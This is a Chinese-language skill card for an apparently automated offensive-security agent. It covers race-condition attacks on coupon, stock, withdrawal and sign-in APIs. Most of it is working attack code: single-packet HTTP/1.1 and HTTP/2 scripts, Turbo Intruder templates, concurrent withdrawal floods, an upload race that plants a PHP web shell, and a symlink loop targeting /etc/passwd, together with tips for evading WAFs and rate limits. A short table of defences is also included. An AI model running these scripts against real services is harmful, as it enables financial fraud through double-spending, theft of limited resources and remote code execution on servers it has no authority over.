---
name: race-condition
aliases: ["券并发能多领一张吗", "提现并发能不能重复提", "签到并发多领了", "串行被拒并发能过", "打了几次结果不稳定"]
description: >-
  券 / 库存 / 提现 / 签到 / 兑换码 / 限额接口的并发竞争工序卡。触发：接口带一次性语义（领券、抢购、
  签到、抽奖、提现申请、验证码校验、试用领取）却没有任何幂等键；串行第二次被拒但并发能过多张；
  或你已经在用 `seq | xargs -P` 打但结果不稳定。产出：单包/多包两条可复现路径 + 「多领一单」的
  三向账面对照（成功次数 / 券张数 / 库存或余额变化）。
group: biz
chain_stage: ② 互联网资产权限·并发面
absorbed:
  - race-condition §2 Turbo Intruder / Last-Byte Sync
  - hunt-race-condition §10 HTTP/2 单包攻击 / §12 验证 / §13 陷阱
  - 单包并发：engine 复用 + gate 开闸等价写法
version: 1.0.0
---

# 并发竞争（把「只允许一次」变成「多领一单」）

## 一、触发信号

- 接口有一次性语义但请求里**没有** `idempotency_key / request_id / nonce / trade_no`：`/coupon/claim`、`/seckill/order`、`/inventory/lock`、`/withdraw/apply`、`/sign/in`、`/lottery/draw`、`/redeem`。
- 串行语义已被证明：连打两次，第二次回 `已领取 / 重复提交 / 库存不足 / 今日已签到`。
- 服务端逻辑是典型 check→use：先 `SELECT` 判断（是否领过 / 库存 > 0 / 次数 < 限额），再 `INSERT`/`UPDATE`，两步之间没有行锁或唯一索引。
- 计数型字段（`used_count / remain / stock / today_count`）在并发后**不等于**操作次数；或你用的多进程 `curl` 命中率忽高忽低——那是连接建立抖动，不是目标没有洞。

## 二、判据（成功判据只有一条：多领一单）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `race-confirmed` | 三向同时成立：① **串行基线**跑 N 次只有 1 次成功 ② **并发**跑 N 次有 K>1 次成功（响应可解析出不同业务凭据，如不同 `coupon_id`/`order_no`）③ **账面**在独立读点看到 K 份资源（券列表 K 张 / 库存减 K / 余额加 K×额），且订单流水只有 1 笔，或 1 份资源被计入多次 | N、K、串行值、三张账面 JSON 片段、复跑结果（≥3 次里成功 ≥2 次） |
| `race-unverified` | 并发回多个 200，但响应体都是同一份数据（同一个 `coupon_id`），或账面只有 1 份 | 只进台账，不进报告 |
| `race-hint` | 并发时错误码分布异常（串行永远 `已领取`，并发出现 `系统繁忙`/`超时`/`库存不足` 混合），或耗时曲线呈尖峰后塌陷 | 记码分布与耗时 |
| `false-positive` | ① 多个 200 里 `coupon_id` 全相同（幂等生效，只是重复回显）② 账面增量 == 1 ③ 并发成功其实是**不同账号/不同 IP 的合法多次**（不是同一主体超额） | 写明排除依据 |

硬门槛：**必须有三向对照**。只报「并发 30 个请求都返回 200」= 未验证；报「成功率 80%」但没有账面 = `false-positive`。

## 三、命令

### 3.1 先跑串行基线（缺这一步，后面无法归因）
```bash
for i in 1 2 3; do
  curl -s -X POST 'https://<TARGET>/api/coupon/claim' -H "Authorization: Bearer <TOKEN>" \
    -H 'Content-Type: application/json' -d '{"code":"<CODE>"}' -w ' <- %{http_code} %{time_total}s\n'
done
curl -s 'https://<TARGET>/api/coupon/mine?page=1&limit=100' -H "Authorization: Bearer <TOKEN>" | jq -c '.data|{total}'
curl -s 'https://<TARGET>/api/product/<PID>' | jq -c '.data|{stock,remain}'
curl -s 'https://<TARGET>/api/wallet' -H "Authorization: Bearer <TOKEN>" | jq -c '.data'
```
串行基线异常（3 次全成功 / 3 次全失败）说明**不是竞态问题** → 回 `order-state-machine` 查幂等缺口。

### 3.2 单包并发（一次 write 推 N 个完整请求，最可靠）
```python
# single_packet.py —— HTTP/1.1 管道化：30 个完整请求塞进一次 sendall，绕开 TLS 与建连抖动
import socket, ssl, time, re
HOST, PATH = '<TARGET_HOST>', '/api/coupon/claim'
BODY = b'{"code":"<CODE>"}'; N = 30
hdr = (f'POST {PATH} HTTP/1.1\r\nHost: {HOST}\r\nAuthorization: Bearer <TOKEN>\r\n'
       f'Content-Type: application/json\r\nContent-Length: {len(BODY)}\r\nConnection: keep-alive\r\n\r\n').encode()
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((HOST, 443), timeout=5), server_hostname=HOST)
t0 = time.time(); s.sendall((hdr + BODY) * N)      # 一次系统调用 → 内核尽量合成最少的段
time.sleep(2.0); s.settimeout(4); buf = b''
try:
    while True:
        c = s.recv(1 << 16)
        if not c: break
        buf += c
except Exception: pass
ids = re.findall(rb'"(?:coupon_id|order_no|trade_no)"\s*:\s*"?([0-9A-Za-z_-]{3,})', buf)
print('elapsed=%.3f bytes=%d http200=%d uniq_biz_id=%d' % (time.time()-t0, len(buf), buf.count(b'HTTP/1.1 200'), len(set(ids))))
```
判据看 `uniq_biz_id`：**K > 1 才是「多领」**；全是同一个 id 就是幂等生效。

### 3.3 Turbo Intruder 两个模板（有 Burp 时用）
```python
# ① Last-Byte Sync（HTTP/1.1 单包）：同一连接 + gate 一次性开闸
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1,
                           requestsPerConnection=100, pipeline=True)   # pipeline=False 会变成串行发！
    for i in range(30): engine.queue(target.req, gate='race1')
    engine.openGate('race1')
def handleResponse(req, interesting):
    if req.status == 200: table.add(req)
```
```python
# ② HTTP/2 单包（真正同时到达）：一发 TCP 段承载 30 个 HEADERS+DATA
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1,
                           requestsPerConnection=1, pipeline=False, engine=Engine.HTTP2)
    for i in range(30): engine.queue(target.req, gate='g2')
    engine.openGate('g2')
def handleResponse(req, interesting):
    if req.status == 200: table.add(req)
```

### 3.4 `seq | xargs` 等价写法（无 Burp 时的批量路径）
```bash
# 朴素版：50 进程并行 curl。能用但不稳（每进程独立建连，抖动 10–200ms）
seq 1 50 | xargs -P 50 -I{} curl -s -o /tmp/race.{}.json -X POST 'https://<TARGET>/api/coupon/claim' \
  -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' -d '{"code":"<CODE>"}' 2>/dev/null
jq -rs '[.[] | .data.coupon_id // empty] | {unique: (unique|length), total: length}' /tmp/race.*.json
# 等价单包版（推荐）：全部走同一个已建好的连接（ab/hey 都做 keepalive 预连）
printf '{"code":"<CODE>"}' > /tmp/race.body
ab -k -c 30 -n 30 -p /tmp/race.body -T 'application/json' -H "Authorization: Bearer <TOKEN>" \
   'https://<TARGET>/api/coupon/claim' 2>/dev/null | grep -E 'Complete requests|Non-2xx'
hey -c 30 -n 30 -m POST -T 'application/json' -H "Authorization: Bearer <TOKEN>" \
   -body '{"code":"<CODE>"}' 'https://<TARGET>/api/coupon/claim' 2>/dev/null | tail -12
```
`xargs` 的价值在**多靶点批量**（一次打多个 code 或多个账号），不在精确同步；要精确同步用 §3.2 那 30 行。

### 3.5 变体与复跑（并发打不开时换这道门；命中一次不算结论）
```bash
seq 1 20 | xargs -P 20 -I{} curl -s -o /dev/null -X POST 'https://<TARGET>/api/draw/once' -H "Authorization: Bearer <TOKEN>"
curl -s 'https://<TARGET>/api/draw/log?page=1&limit=100' -H "Authorization: Bearer <TOKEN>" | jq -c '.data|{total}'
for r in 1 2 3 4 5; do python3 single_packet.py | tee /tmp/race.round.$r.log; done
grep -h uniq_biz_id /tmp/race.round.*.log | awk '{print $1}' | sort | uniq -c
```
限流/频控优先在网关层，换源 IP 或路径变体（`/API/SMS/SEND`、`//api/x`、`?x=1`）比改参数有效；提现类并发**只用 1 元、打到 3–5 笔就停**（见 §六）。

### 补充：2. 工具：Turbo Intruder（Burp Suite）

旧版原始模板留作**反面基线**——`concurrentConnections=50` + `requestsPerConnection=100` + `pipeline=False` 会把请求排队串行发出，服务端看到的永远是串行流量（对照 §五.1）：

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=50,
                           requestsPerConnection=100,
                           pipeline=False)
    for i in range(50):
        engine.queue(target.req, str(i))

def handleResponse(req, interesting):
    if 'success' in req.response or '200' in req.status:
        table.add(req)
```

Last-Byte Sync 的 gate 语义（先排 N 个不含最后一字节、再 `openGate` 一次放闸；等价于 §3.3，连接数按目标承载取 20）：

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=20,
                           requestsPerConnection=1,
                           pipeline=False)
    for i in range(20):
        engine.queue(target.req, gate='race')
    engine.openGate('race')
```

### 补充：3. Python 并发脚本

`threading.Barrier` 同步启动（比裸 `Thread` 更小的时间差）：

```python
import requests, threading
TARGET = "http://<TARGET>/api/redeem_coupon"
HEADERS = {"Authorization": "Bearer <TOKEN>", "Content-Type": "application/json"}
PAYLOAD = {"coupon_code": "<CODE>"}
results = []; lock = threading.Lock()
def attack():
    try:
        r = requests.post(TARGET, json=PAYLOAD, headers=HEADERS, timeout=10)
        with lock: results.append((r.status_code, r.text[:100]))
    except Exception as e:
        with lock: results.append((0, str(e)))
N = 30
barrier = threading.Barrier(N)
def synchronized_attack():
    barrier.wait(); attack()
threads = [threading.Thread(target=synchronized_attack) for _ in range(N)]
for t in threads: t.start()
for t in threads: t.join()
success = [(s, b) for s, b in results if s == 200 and 'success' in b.lower()]
print(f"总请求 {N}，成功 {len(success)}")
for s, b in success: print(f" [{s}] {b}")
```

aiohttp 版（一次 `gather` 并发，吞吐高但**不保证同时到达**，见 §五.11）：

```python
import asyncio, aiohttp
async def redeem(session, coupon):
    async with session.post('/api/redeem', json={'code': coupon},
                            headers={'Authorization': 'Bearer <TOKEN>'}) as r:
        return await r.json()
async def race(coupon, n=30):
    async with aiohttp.ClientSession() as session:
        results = await asyncio.gather(*[redeem(session, coupon) for _ in range(n)])
    ok = [r for r in results if r.get('status') == 'ok']
    print(f"成功 {len(ok)}/{n} 次")
asyncio.run(race("<CODE>", 30))
```

提现类（余额 100、最低提现 10，并发 20 次 100 应只成功一次）：

```python
import requests, threading
def withdraw(amount, token):
    r = requests.post('https://<TARGET>/api/withdraw', json={'amount': amount},
                      headers={'Authorization': f'Bearer {token}'})
    print(r.status_code, r.json().get('message', ''))
ts = [threading.Thread(target=withdraw, args=(100, '<TOKEN>')) for _ in range(20)]
[t.start() for t in ts]; [t.join() for t in ts]
```

### 补充：5. HTTP/2 单连接并发（最精准）

httpx（`pip install httpx[http2]`）：一个连接、20 个 stream，抖动只剩事件循环开销：

```python
import httpx, asyncio
async def race_h2():
    async with httpx.AsyncClient(http2=True) as client:
        tasks = [client.post('https://<TARGET>/api/redeem', json={'code': '<CODE>'},
                             headers={'Authorization': 'Bearer <TOKEN>'}) for _ in range(20)]
        for r in await asyncio.gather(*tasks):
            if 'success' in r.text.lower():
                print('[HIT]', r.status_code, r.text[:80])
asyncio.run(race_h2())
```

手搓 h2（ALPN 要 h2；开 20 个 stream 但 `end_stream=False`，最后同一个 send 里全部 `end_stream` → 真正单包到达）：

```python
import h2.connection, h2.config, socket, ssl
ctx = ssl.create_default_context(); ctx.set_alpn_protocols(['h2'])
sock = ctx.wrap_socket(socket.create_connection((HOST, 443)), server_hostname=HOST)
conn = h2.connection.H2Connection(config=h2.config.H2Configuration())
conn.initiate_connection(); sock.sendall(conn.data_to_send())
streams = []
for i in range(20):
    sid = conn.get_next_available_stream_id()
    conn.send_headers(sid, headers, end_stream=False)
    streams.append(sid)
for sid in streams:
    conn.end_stream(sid)
sock.sendall(conn.data_to_send())
```

认什么：`curl -I --http2 https://<TARGET>/` 回 `HTTP/2 200`，且存在限次操作（券/积分/提现/投票/抢购）。

### 补充：多端点单包竞态（Multi-Endpoint Race）

两个端点共享同一条件检查时（核销 + 订单状态查询、改密 + 邮箱验证、转账 + 余额读），在同一个 TCP 包里一写一读/两写，吃 TOCTOU 窗口：stream1 = `POST /redeem`，stream2 = `POST /redeem`（同码二次）或 `GET /balance`（读中间态）。

算成：写执行了两次（双重核销/双重转账），或读到了写操作的中间态数据。假点：后端对同一资源加了分布式锁/乐观锁版本号，或行锁阻塞了第二个请求。

### 补充：4.3 文件上传竞争（WebShell）

上传与「移动/校验」之间存在窗口时，一边循环上传、一边循环访问目标路径：

```python
import requests, threading
UPLOAD_URL = 'http://<TARGET>/upload'
ACCESS_URL = 'http://<TARGET>/uploads/tgs.php'
FILES = {'file': ('tgs.php', b'<?php system($_GET["c"]); ?>', 'image/jpeg')}
found = threading.Event()
def upload_loop():
    while not found.is_set(): requests.post(UPLOAD_URL, files=FILES, timeout=5)
def access_loop():
    while not found.is_set():
        r = requests.get(ACCESS_URL + '?c=id', timeout=2)
        if 'uid=' in r.text:
            print('[SHELL]', r.text[:100]); found.set()
tu = threading.Thread(target=upload_loop, daemon=True); ta = threading.Thread(target=access_loop)
tu.start(); ta.start(); ta.join()
```

### 补充：COS/OSS 回源竞态覆盖

对象存储做 CDN 回源、上传接口允许指定 key、或上传后异步处理（缩略图/水印/审核）时，在审核完成前用相同 key 覆盖原文件，或同时上传同名文件吃 Last-Write-Wins。

算成：恶意文件（WebShell / XSS HTML / 钓鱼页）替换了合法文件并被 CDN 分发。假点：桶开了版本控制（每次上传生成新版本）、key 带随机后缀。

### 补充：6. 检测与防御（汇报用）

| 问题 | 正确防御 | 缺失防御（= 我们在目标上看到的现象） |
|---|---|---|
| 余额/积分超用 | 数据库事务 + 行锁（`SELECT ... FOR UPDATE`） | 仅检查内存里的值 |
| 优惠码重复 | 原子标记 + 数据库唯一索引 | `SELECT` → `UPDATE` 非原子 |
| 文件上传窗口 | 先存临时路径再校验，校验后才公开可达 | 上传即公开访问 |
| 注册重复 | 数据库唯一约束 | 仅应用层 `if exists` 检查 |

汇报时把这张表原样给业务方：它同时解释了「为什么 K>1」与「改哪一行能修」。

### 补充：offensive-race-condition 的可执行细节

**多步流程只在「最后一步」开闸**（前几步单发，避免顺序被打乱）：

```text
Step 1: start purchase        （单发）
Step 2: apply coupon          （单发）
Step 3: 20 个 confirm order 同时发  ← 竞态窗口在这里
```

客户端侧同步用 Event 门闩（比 `sleep` 可靠）：

```python
import threading, time, requests
gate = threading.Event()
def hit():
    gate.wait()
    requests.post('https://<TARGET>/api/withdraw', json={'amount':'100'}, headers={'Authorization':'Bearer <TOKEN>'})
for _ in range(50):
    threading.Thread(target=hit, daemon=True).start()
time.sleep(2); gate.set()        # 所有线程在这一刻同时发出
```

**PHP 默认会话文件锁会把同一会话的并发串行化**（你会误判「并发不成立」）：`session_start()` 会锁住 session 文件，同一 Cookie 的 N 个请求变成排队。解法：用**多个会话/多个账号**打同一个资源，或先确认该站 session handler 不是 files 锁。这是「明明并发却永远只成功一次」的头号原因。

**数据库层要判「有没有行锁」，这是竞态的根**：

```sql
START TRANSACTION;
SELECT balance FROM accounts WHERE id = 123;              -- 只读判断
-- 这里并行发第二笔，若能同时读到同一余额 ⇒ 没行锁
UPDATE accounts SET balance = balance - 100 WHERE id = 123;
COMMIT;

SELECT * FROM accounts WHERE id = 123 FOR UPDATE;          -- 有行锁时这条会挡第二笔
LOCK TABLE accounts IN EXCLUSIVE MODE;                     -- 表级锁
```

隔离级别（`READ UNCOMMITTED / READ COMMITTED / REPEATABLE READ / SERIALIZABLE`）决定默认能否竞态：默认 RC 最容易出，RR/SERIALIZABLE 会挡住一部分——目标用什么级别，先在 SQLi/配置里查清再下结论。

**同源变体（都可复用本卡的三向账面对照）**：MFA 校验与受保护资源之间的竞态（一次 OTP 换多个会话）、密码重置码复用（同一码并发换两次 token）、上传-下载竞态（先传一半让服务端处理）、竞价狙击（绕过最小加价幅度）、签到/抽奖次数绕过。

### 补充：offensive-toctou 的可执行细节

> 源卡 `hermes-skills/security/offensive-toctou/SKILL.md`（12855 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Filesystem TOCTOU**

```bash
# Setup target — privileged binary that writes to user-supplied path after access() check
victim --output /tmp/.attacker/output

# Race loop
while true; do
  ln -sf /etc/passwd /tmp/.attacker/output 2>/dev/null
  ln -sf /tmp/.attacker/legit /tmp/.attacker/output 2>/dev/null
done &

# Run victim repeatedly
while true; do victim --output /tmp/.attacker/output; done
```

**Window-Widening Primitives**

```python
# fusepy
class SlowFS(Operations):
    def getattr(self, path, fh=None):
        if path == '/trigger':
            time.sleep(5)   # stretch the check
        return os.lstat(self.root + path).__dict__
```

**The Core Pattern**

```c
// Vulnerable
if (access(path, W_OK) == 0) {     // check  — resolves "path" now
    fd = open(path, O_WRONLY);     // use    — re-resolves "path" later
    write(fd, attacker_data, n);
}
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 券/权益多领 | 单位价值 × 可重复轮次 = 最大收益 | 本卡 §3.5，出结论 |
| 库存超卖（库存减 K、订单 K 笔） | 按商品价算资金影响 | `payment-integrity` |
| 提现并发多笔成功 | 立刻停手，只记录风险敞口（单笔 × 笔数） | `exfil`/报告，业务方冲正 |
| 余额并发双花 | 三向账面对照后交资金卡 | `payment-integrity` |
| 并发打不开但串行可重复 | 是幂等缺口不是竞态 | `order-state-machine` |
| 限流绕过成功（频控/短信） | 转撞库/枚举放大 | `credential-attack` |

## 五、常见假阴性（最容易判成「没有竞态」）

1. **`requestsPerConnection=100` + `pipeline=False`**：Turbo Intruder 会把请求排队串行发出，服务端看到的永远是串行流量，只有一个成功。改 `pipeline=True` 或 `Engine.HTTP2`。
2. **多进程 `curl` 当并发**：每进程独立 `connect()`+TLS 握手，30 个请求实际到达散布在 10–200ms，比服务端 check→use 窗口宽两个数量级。用 §3.2 单包，或 `ab -k`/`hey`。
3. **负载均衡把并发拆到多台后端**：每台各自加锁，看起来「并发无效」。判据：`X-Served-By` / `Set-Cookie` 是否轮换，能固定就固定到单台。
4. **WAF/Rate-limit 先把并发吃掉**：一半请求回 429/验证码，成功数被压成 1。先 `-c 5` 试水线再抬，或换路径变体绕过频控层。
5. **只打一次就下结论**：竞态命中率天然 20%–80%。打一轮拿到 1 次成功不能证明串行也能成功，打一轮 0 也不能否定；至少复跑 5 轮看 K 分布。
6. **唯一索引在但你换了参数维度**：`(user_id,coupon_id)` 唯一索引对同一 code 有效，但接口若接受数组或 `quantity`，一次请求插多条就绕过——那是批量参数，不是竞态。
7. **账面读点全在同一个缓存**：券列表/余额/库存都走同一 Redis 快照，K 看着是 3 校验时又变回 1。换读点（后台列表/对账单/重新登录后复读）。
8. **多端点竞态读到中间态就当"双重写入"**：读端点回的可能是缓存快照；必须确认写端点自己的流水账（订单表/核销表）真有两条。
9. **对象存储版本控制把覆盖吃掉就判"覆盖不了"**：上传成功、CDN 上还是旧文件，说明桶开了版本控制或 key 被重写；改成「同 key 并发 + 立刻回源拉取比对哈希」再判。
10. **有分布式锁/乐观锁版本号就判"没有竞态"**：锁只在同一资源键上生效，换资源维度（另一张券、另一个 sku 的库存）或换租户维度常能绕开；判死前至少换一个 key 试一次。
11. **`asyncio.gather` / 多线程当"同时到达"**：事件循环与 GIL 都会把请求散到几十毫秒；真判据仍是「单包 / `ab -k` / h2 单发」+ 至少 3 轮复跑。
12. **Turbo Intruder 显示 `200` 全中但 `uniq_biz_id` 只有 1**：那是幂等生效（服务端按你的 token+code 去重），不是竞态失败；换账号维度或换资源维度再试，别在同参数上刷。

## 六、清理与留痕

- **金额类目标先算风险敞口再打**：提现/退款并发只用最小金额（1 元/0.01），到 3–5 笔就停，写下「已产生 N 笔，合计 X 元，需业务方冲正」。
- 券/签到/试用这类无资金目标可以打满，结束时导出领取记录（`coupon_id` + 时间 + 接口）供业务方回收，同时作为证据。
- 落 `<RUN>/04-race/`：`single_packet.py`、`baseline.log`、`round.{1..5}.log`、`ledger.json`。**基线日志必须与并发日志一起交付**——没有基线，K>1 无法归因。
- 一次命中就把 payload 与 N 值写进留痕（`N=30, K=7, 复跑 5 轮命中 4 轮`）；别留定时任务，别在目标侧落文件。

## 七、与相邻卡分工

本卡只负责「同时到达的多个相同请求是否被当成多次」。串行就能重复提交的幂等缺口交 `order-state-machine`；并发导致的资金双花证据与差额计算交 `payment-integrity`；库存/订单表整表核对交 `api-bulk-dump`；并发绕过限流后要枚举账号交 `credential-attack`。本卡不评判业务影响，只交付「N、K、账面三向」三个数。
